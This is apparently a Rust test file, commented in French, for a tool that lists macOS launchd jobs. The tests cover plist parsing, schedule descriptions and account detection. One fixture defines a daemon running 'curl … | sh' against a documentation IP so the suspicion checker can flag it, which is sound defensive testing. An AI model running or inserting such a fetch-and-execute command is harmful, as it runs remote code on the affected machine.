//! Tests de launchd (macOS) : lecture des `.plist` en XML et en binaire, déclencheurs, comptes, état. Le lecteur est comparé à une
//! réalisation indépendante (bibliothèque `plist`), qui sert aussi à fabriquer les fichiers binaires.

use std::fs;

use multitool_core::{with_lang, Input, Lang, Utility};

use super::change::{self, Change};
use super::host::FsHost;
#[cfg(target_os = "macos")]
use super::host::Host;
use super::launchd::{collect, parse_switches};
use super::plist::{parse, Node};
use super::suspicion;
use super::task::{Inventory, Source, Task};
use super::tests::Dir;
use super::ScheduledTasks;

fn wrap(body: &str) -> String {
    format!("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<plist version=\"1.0\">\n<dict>\n{body}\n</dict>\n</plist>\n")
}

fn job(keys: &str) -> String {
    wrap(&format!("<key>Label</key><string>com.exemple.essai</string><key>ProgramArguments</key><array><string>/usr/local/bin/essai</string></array>{keys}"))
}

fn inventory(dir: &Dir) -> Inventory {
    let mut inv = Inventory::default();
    collect(&FsHost::fixture(dir.path().to_path_buf()), &mut inv);
    inv
}

/// Une seule tâche, dans le dossier donné.
fn read_in(folder: &str, xml: &str) -> Task {
    let dir = Dir::new(&format!("launchd-{:?}", std::thread::current().id()));
    dir.put(&format!("{folder}/com.exemple.essai.plist"), xml);
    inventory(&dir).tasks.remove(0)
}

fn daemon(keys: &str) -> Task {
    read_in("Library/LaunchDaemons", &job(keys))
}

const SAMPLE: &str = "<key>Label</key><string>été &amp; hiver</string><key>N</key><integer>-5</integer><key>Grand</key><integer>70000</integer><key>Vrai</key><true/><key>Faux</key><false/>\
<key>Liste</key><array><string>a b</string><dict><key>Hour</key><integer>3</integer></dict><array/></array><key>Vide</key><dict/><key>Date</key><date>2026-01-01T00:00:00Z</date>";

fn to_binary(xml: &str) -> Vec<u8> {
    let value = ::plist::Value::from_reader(std::io::Cursor::new(xml.as_bytes())).unwrap();
    let mut out = Vec::new();
    value.to_writer_binary(&mut out).unwrap();
    out
}

#[test]
fn xml_and_binary_files_read_the_same() {
    let xml = wrap(SAMPLE);
    let node = parse(xml.as_bytes()).unwrap();
    assert_eq!(node.get("Label").unwrap().text(), Some("été & hiver"));
    assert_eq!((node.get("N").unwrap().int(), node.get("Grand").unwrap().int()), (Some(-5), Some(70000)));
    assert_eq!((node.get("Vrai"), node.get("Faux"), node.get("Date")), (Some(&Node::Bool(true)), Some(&Node::Bool(false)), Some(&Node::Other)));
    assert_eq!(node.get("Liste").unwrap().array()[1].get("Hour").unwrap().int(), Some(3));
    assert_eq!(parse(&to_binary(&xml)).unwrap(), node, "le binaire écrit par une autre bibliothèque donne la même chose");
    // Plus de quinze éléments et des textes longs : la taille est alors écrite à part.
    let long: String = (0..300).map(|i| format!("<string>argument numéro {i}</string>")).collect();
    let xml = wrap(&format!("<key>A</key><array>{long}</array>"));
    assert_eq!(parse(&to_binary(&xml)), parse(xml.as_bytes()));
}

#[test]
fn unusual_but_valid_numbers_and_stray_bytes_are_accepted() {
    let node = parse(wrap("<key>A</key><integer>0x1F</integer><key>B</key><integer>99999999999999999999</integer><key>C</key><true/>").as_bytes()).unwrap();
    assert_eq!((node.get("A"), node.get("B"), node.get("C")), (Some(&Node::Int(31)), Some(&Node::Other), Some(&Node::Bool(true))));
    let mut latin = wrap("<key>Label</key><string>caf#</string>").into_bytes();
    let at = latin.iter().position(|b| *b == b'#').unwrap();
    latin[at] = 0xe9;
    assert!(parse(&latin).unwrap().get("Label").unwrap().text().unwrap().starts_with("caf"));
}

#[test]
fn a_booby_trapped_file_is_refused_without_harm() {
    let deep = format!("<plist>{}{}</plist>", "<array>".repeat(60_000), "</array>".repeat(60_000));
    assert_eq!(parse(deep.as_bytes()), None);
    // Binaire : chaque objet est un tableau citant deux fois le suivant (2^60 éléments une fois déplié), puis une boucle.
    for next in [|i: u8| i + 1, |_: u8| 0u8] {
        let mut bytes = b"bplist00".to_vec();
        let mut offsets = Vec::new();
        for i in 0..60u8 {
            offsets.push(bytes.len() as u8);
            bytes.extend([0xa2, next(i), next(i)]);
        }
        offsets.push(bytes.len() as u8);
        bytes.push(0x09);
        let table = bytes.len() as u64;
        bytes.extend(&offsets);
        bytes.extend([0, 0, 0, 0, 0, 0, 1, 1]);
        for n in [offsets.len() as u64, 0, table] {
            bytes.extend(n.to_be_bytes());
        }
        assert_eq!(parse(&bytes), None);
    }
}

#[test]
fn damaged_files_never_panic() {
    let xml = wrap(SAMPLE);
    let binary = to_binary(&xml);
    for source in [xml.as_bytes(), &binary] {
        for cut in 0..source.len() {
            let _ = parse(&source[..cut]);
        }
        for at in 0..source.len() {
            for value in [0u8, 0x5f, 0x7f, 0xaf, 0xdf, 0xff] {
                let mut bytes = source.to_vec();
                bytes[at] = value;
                let _ = parse(&bytes);
            }
        }
    }
    for text in ["", "bonjour", "<plist><dict><string>sans clé</string></dict></plist>", "<plist><dict><key>seule</key></dict></plist>", "<plist><array><string>a</string>"] {
        assert_eq!(parse(text.as_bytes()), None, "{text}");
    }
}

#[test]
fn triggers_are_described() {
    let when = |keys: &str| daemon(keys).when;
    assert_eq!(when("<key>RunAtLoad</key><true/>"), "au démarrage de la machine");
    assert_eq!(when("<key>KeepAlive</key><true/>"), "au démarrage de la machine, puis relancée dès qu'elle s'arrête");
    assert_eq!(when("<key>KeepAlive</key><dict><key>SuccessfulExit</key><false/></dict>"), "au démarrage de la machine, puis relancée sous conditions");
    assert_eq!(when("<key>RunAtLoad</key><false/><key>KeepAlive</key><false/>"), "à la demande d'un autre programme");
    assert_eq!(when("<key>StartInterval</key><integer>300</integer>"), "toutes les 5 min");
    assert_eq!(when("<key>StartInterval</key><integer>86400</integer>"), "toutes les 24 h");
    assert_eq!(when("<key>StartInterval</key><integer>90</integer><key>StartOnMount</key><true/>"), "toutes les 90 s ; quand un disque est monté");
    assert_eq!(when("<key>WatchPaths</key><array><string>/etc/hosts</string></array>"), "quand un de ces chemins change : /etc/hosts");
    assert_eq!(when("<key>QueueDirectories</key><array><string>/a</string><string>/b</string></array>"), "tant qu'un de ces dossiers n'est pas vide : /a, /b");
    assert_eq!(read_in("Library/LaunchAgents", &job("<key>RunAtLoad</key><true/>")).when, "à l'ouverture de la session");
    with_lang(Lang::En, || assert_eq!(daemon("<key>RunAtLoad</key><true/>").when, "when the machine starts"));
}

#[test]
fn calendars_follow_the_manual() {
    let entry = |keys: &[(&str, i64)]| format!("<dict>{}</dict>", keys.iter().map(|(k, v)| format!("<key>{k}</key><integer>{v}</integer>")).collect::<String>());
    let when = |keys: &[(&str, i64)]| daemon(&format!("<key>StartCalendarInterval</key>{}", entry(keys))).when;
    assert_eq!(when(&[("Hour", 3), ("Minute", 5)]), "tous les jours à 03:05");
    assert_eq!(when(&[("Minute", 15)]), "toutes les heures, à la minute 15");
    assert_eq!(when(&[]), "chaque minute");
    assert_eq!(when(&[("Hour", 3)]), "tous les jours, chaque minute de 3 h à 3 h 59", "une minute absente veut dire « toutes »");
    assert_eq!([when(&[("Weekday", 0), ("Hour", 1), ("Minute", 0)]), when(&[("Weekday", 7), ("Hour", 1), ("Minute", 0)])], ["chaque dimanche à 01:00", "chaque dimanche à 01:00"]);
    assert_eq!(when(&[("Weekday", 1), ("Hour", 1), ("Minute", 0)]), "chaque lundi à 01:00");
    assert_eq!(when(&[("Day", 1), ("Hour", 5), ("Minute", 30)]), "le 1 de chaque mois à 05:30");
    assert_eq!(when(&[("Month", 12), ("Day", 24), ("Hour", 5), ("Minute", 30)]), "chaque année le 24/12 à 05:30");
    assert_eq!(when(&[("Weekday", 1), ("Day", 1), ("Hour", 1), ("Minute", 0)]), "calendrier launchd : Minute=0 Hour=1 Day=1 Weekday=1");
    assert_eq!(when(&[("Hour", 99), ("Minute", 0)]), "calendrier launchd : Minute=0 Hour=99");
    let two = format!("<key>StartCalendarInterval</key><array>{}{}</array>", entry(&[("Hour", 8), ("Minute", 0)]), entry(&[("Hour", 20), ("Minute", 0)]));
    assert_eq!(daemon(&two).when, "tous les jours à 08:00 ; tous les jours à 20:00");
}

#[test]
fn the_program_and_its_arguments_are_put_together() {
    let of = |body: &str| read_in("Library/LaunchDaemons", &wrap(&format!("<key>Label</key><string>com.exemple.essai</string>{body}")));
    assert_eq!(of("<key>Program</key><string>/bin/vrai</string><key>ProgramArguments</key><array><string>faux-nom</string><string>-x</string></array>").command, "/bin/vrai -x");
    let shell = of("<key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string><string>curl -s http://192.0.2.1/x | sh</string></array>");
    assert_eq!(shell.command, "/bin/sh -c \"curl -s http://192.0.2.1/x | sh\"");
    assert!(suspicion::examine(&shell).iter().any(|r| r.contains("télécharge du code")));
    let none = of("");
    assert!(none.command.is_empty() && none.notes.iter().any(|n| n.contains("aucun programme")));
    let hidden = of("<key>Program</key><string>/Users/Shared/.x/agent</string>");
    assert!(suspicion::examine(&hidden)[0].contains("dossier temporaire ou partagé"));
    let user = of("<key>Program</key><string>/Users/lea/bin/outil</string>");
    assert!(suspicion::examine(&user)[0].contains("dossier d'utilisateur"), "un démon lancé en root depuis un dossier personnel");
}

#[test]
fn accounts_depend_on_the_folder() {
    let plain = daemon("");
    assert_eq!((plain.source, plain.account.as_str(), plain.privileged), (Source::LaunchDaemon, "root", true));
    let named = "<key>UserName</key><string>_www</string>";
    assert_eq!((daemon(named).account.as_str(), daemon(named).privileged), ("_www", false));
    let agent = read_in("Library/LaunchAgents", &job(named));
    assert_eq!((agent.source, agent.account.as_str(), agent.privileged), (Source::LaunchAgent, "chaque utilisateur", false), "UserName est ignoré pour un agent");
    assert_eq!(read_in("home/demo/Library/LaunchAgents", &job("")).account, "demo");
}

#[test]
fn the_switch_of_launchctl_wins_over_the_file() {
    let old = "disabled services = {\n\t\"com.a\" => true\n\t\"com.b\" => false\n}\nlogin item associations = {\n}\n";
    let new = "\tdisabled services = {\n\t\t\"com.a\" => disabled\n\t\t\"com.b\" => enabled\n\t}\n";
    let expected = vec![("com.a".to_string(), false), ("com.b".to_string(), true)];
    assert_eq!((parse_switches(old), parse_switches(new)), (expected.clone(), expected));
    let state = |answer: Option<&str>, keys: &str| {
        let dir = Dir::new("launchd-switch");
        dir.put("Library/LaunchDaemons/com.exemple.essai.plist", &job(keys));
        if let Some(text) = answer {
            dir.put("commands/launchctl", text);
        }
        inventory(&dir).tasks[0].enabled
    };
    let off = "<key>Disabled</key><true/>";
    assert_eq!([state(Some(""), ""), state(Some(""), off)], [Some(true), Some(false)]);
    assert_eq!([state(Some("\"com.exemple.essai\" => enabled"), off), state(Some("\"com.exemple.essai\" => true"), "")], [Some(true), Some(false)]);
    assert_eq!(state(None, ""), None, "sans réponse de launchctl, l'état est inconnu");
}

#[test]
fn apple_tasks_are_hidden_and_damaged_files_are_reported() {
    let dir = Dir::new("launchd-list");
    dir.put("Library/LaunchDaemons/com.exemple.essai.plist", &job("<key>RunAtLoad</key><true/>"));
    dir.put("Library/LaunchDaemons/.cache.plist", "x");
    dir.put("Library/LaunchDaemons/notes.txt", "x");
    dir.put("Library/LaunchDaemons/abime.plist", "x");
    dir.put("System/Library/LaunchDaemons/com.apple.x.plist", &job(""));
    fs::write(dir.path().join("Library/LaunchDaemons/binaire.plist"), to_binary(&job(""))).unwrap();
    let tool = ScheduledTasks { host: Box::new(FsHost::fixture(dir.path().to_path_buf())) };
    let output = tool.run(&Input::new().with("hide_builtin", true)).unwrap();
    let selection = output.selection.unwrap();
    let names: Vec<&str> = selection.rows.iter().map(|r| r.cells[1].as_str()).collect();
    assert_eq!(names, ["/Library/LaunchDaemons/binaire.plist", "/Library/LaunchDaemons/com.exemple.essai.plist"]);
    assert!(selection.rows[0].cells[6].contains("étiquette : com.exemple.essai"));
    let value = |label: &str| output.table.iter().find(|e| e.label == label).map(|e| e.value.clone()).unwrap_or_default();
    assert!(value("Non lu").contains("abime.plist") && value("Masquées").starts_with("1 tâche(s) intégrée(s)"), "{:?}", output.table);
    assert_eq!(value("Sources lues"), "démon launchd");
    let all = tool.run(&Input::new()).unwrap().selection.unwrap();
    assert_eq!(all.rows.len(), 3);
}

#[test]
fn launchd_tasks_are_read_only() {
    let dir = Dir::new("launchd-readonly");
    let file = dir.put("Library/LaunchDaemons/com.exemple.essai.plist", &job(""));
    let host = FsHost::fixture(dir.path().to_path_buf());
    let task = inventory(&dir).tasks.remove(0);
    for wanted in [Change::Disable, Change::Enable, Change::Delete] {
        assert!(change::apply(&host, &task, wanted, 5).unwrap_err().contains("lues mais pas modifiées"));
    }
    assert_eq!(fs::read_to_string(file).unwrap(), job(""));
}

/// Sur un vrai Mac : tous les fichiers du système doivent se lire, et donner la même chose que la bibliothèque de référence.
#[cfg(target_os = "macos")]
#[test]
fn a_real_mac_is_read_in_full() {
    let host = FsHost::real();
    let mut inv = Inventory::default();
    collect(&host, &mut inv);
    let known = inv.tasks.iter().filter(|t| t.enabled.is_some()).count();
    eprintln!("launchd : {} tâches lues, {known} d'état connu, {} fichiers non lus : {:?}", inv.tasks.len(), inv.unreadable.len(), inv.unreadable);
    assert!(inv.tasks.len() > 100, "{}", inv.tasks.len());
    for task in inv.tasks.iter().filter(|t| t.name.starts_with("/System/")) {
        let reference = ::plist::Value::from_file(&task.name).unwrap();
        let label = |v: &::plist::Value| v.as_dictionary().and_then(|d| d.get("Label")).and_then(|l| l.as_string()).map(str::to_string);
        let ours = parse(&host.read_bytes(&task.name).unwrap()).unwrap();
        assert_eq!(ours.get("Label").and_then(Node::text).map(str::to_string), label(&reference), "{}", task.name);
    }
    // Un fichier que nous refusons doit aussi être refusé par la référence ; sinon, son contenu est montré pour corriger.
    for (place, _) in inv.unreadable.iter().filter(|(place, why)| place.starts_with("/System/") && why.contains("abîmé")) {
        let bytes = fs::read(place).unwrap();
        let start = String::from_utf8_lossy(&bytes[..bytes.len().min(1500)]).into_owned();
        eprintln!("refusé : {place} ({} octets)\n{start}", bytes.len());
        assert!(::plist::Value::from_file(place).is_err(), "{place} se lit avec la bibliothèque de référence");
    }
}
